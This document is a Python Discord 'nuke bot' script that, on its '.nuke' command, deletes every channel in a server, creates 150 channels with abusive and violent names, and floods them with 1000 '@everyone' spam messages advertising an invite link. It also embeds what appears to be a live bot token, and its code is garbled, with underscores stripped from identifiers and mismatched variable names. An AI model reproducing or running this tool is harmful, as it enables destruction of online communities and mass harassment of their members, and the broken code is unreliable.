xo0i - Custom nuke bot

import asyncio
import discord
from discord.ext import commands
import random
import time

--- CONFIGURE THESE ---
BOTTOKEN = "MTQ4MDQzMzIyMDIyMTkzMTY1MQ.GoPe7c.dhPPpVw6PIhfn9DjRy7MVamaeExXYlUCUTtwVE"
PREFIX = "."

Nuke Configuration
CHANNELNAME = "nuked"
MESSAGE = "@everyone @here nuked by Vanir https://discord.gg/vZpzYaBHyM"
AMOUNTOFCHANNELS = 150
AMOUNTOFMESSAGES = 1000

Random channel name variations (optional - set to None to use CHANNELNAME)
RANDOMCHANNELNAMES = [
    "fucked-by-vanir",
    "nuked-by-vanir",
    "get-fucked-pussies",
    "nuke-india",
    "raped-by-vanir",
    "get-fucked"
]

Set to None to always use CHANNELNAME, or keep the list for random names
USERANDOMNAMES = True  # Set to False to use CHANNELNAME only

-----------------------
DO NOT MODIFY BEYOND THIS POINT UNLESS YOU KNOW WHAT YOU'RE DOING!
-----------------------

def getchannelname():
    """Get channel name (random or fixed)"""
    if USERANDOMNAMES and RANDOMCHANNELNAMES:
        return random.choice(RANDOMCHANNELNAMES)
    return CHANNELNAME

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.messagecontent = True

bot = commands.Bot(commandprefix=PREFIX, intents=intents)

async def sendmessagesfast(channels, message, total):
    """Send messages with rate limiting using semaphore"""
    if not channels:
        return
    
    semaphore = asyncio.Semaphore(50)
    
    async def sendwithlimit(channel, msg):
        async with semaphore:
            try:
                await channel.send(msg)
            except Exception:
                pass
    
    tasks = []
    for i in range(total):
        channel = channels[i % len(channels)]
        tasks.append(sendwithlimit(channel, message))
    
    await asyncio.gather(tasks, returnexceptions=True)

async def nukeserver(guild: discord.Guild):
    """Main nuke logic - deletes all channels, creates new ones, and spams messages"""
    print(f"Starting nuke on {guild.name} ({guild.id})")
    starttime = time.perfcounter()

    # Step 1: Delete all channels
    print("Deleting all channels...")
    await asyncio.gather(
        (channel.delete() for channel in guild.channels),
        returnexceptions=True
    )

    # Step 2: Create new channels
    print(f"Creating {AMOUNTOFCHANNELS} channels...")
    async def createraidchannel():
        return await guild.createtextchannel(getchannelname())
    
    channels = await asyncio.gather(
        (createraidchannel() for  in range(AMOUNTOFCHANNELS)),
        returnexceptions=True
    )

    # Step 3: Send messages
    textchannels = [c for c in channels if isinstance(c, discord.TextChannel)]
    if textchannels:
        print(f"Sending {AMOUNTOFMESSAGES} messages...")
        await sendmessagesfast(textchannels, MESSAGE, AMOUNTOFMESSAGES)

    elapsed = time.perfcounter() - starttime
    print(f"Nuke completed in {elapsed:.2f} seconds!")

@bot.event
async def onready():
    print(f"Bot is online as {bot.user}")
    print(f"Prefix: {PREFIX}")
    print(f"Command: {PREFIX}nuke")
    print("="  50)

@bot.command(name="nuke")
async def nuke(ctx):
    """Nuke the current server"""
    # Check if user has administrator permission
    if not ctx.author.guildpermissions.administrator:
        await ctx.send("❌ You need Administrator permission to use this command!")
        return

    # Confirm the nuke
    await ctx.send("💣 Nuking server in progress...")
    
    # Execute the nuke
    await nukeserver(ctx.guild)

@bot.command(name="config")
async def config(ctx):
    """Show current configuration"""
    configmsg = f"""
Current Configuration:
📝 Channel Name: {CHANNEL_NAME}
🎲 Random Names: {'Enabled' if USE_RANDOM_NAMES else 'Disabled'}
💬 Message: {MESSAGE[:50]}...
📊 Channels: {AMOUNT_OF_CHANNELS}
📨 Messages: {AMOUNT_OF_MESSAGES}
    """
    await ctx.send(configmsg)

if name == "main":
    print("Starting Nuke Bot...")
    print("="  50)
    bot.run(BOTTOKEN)
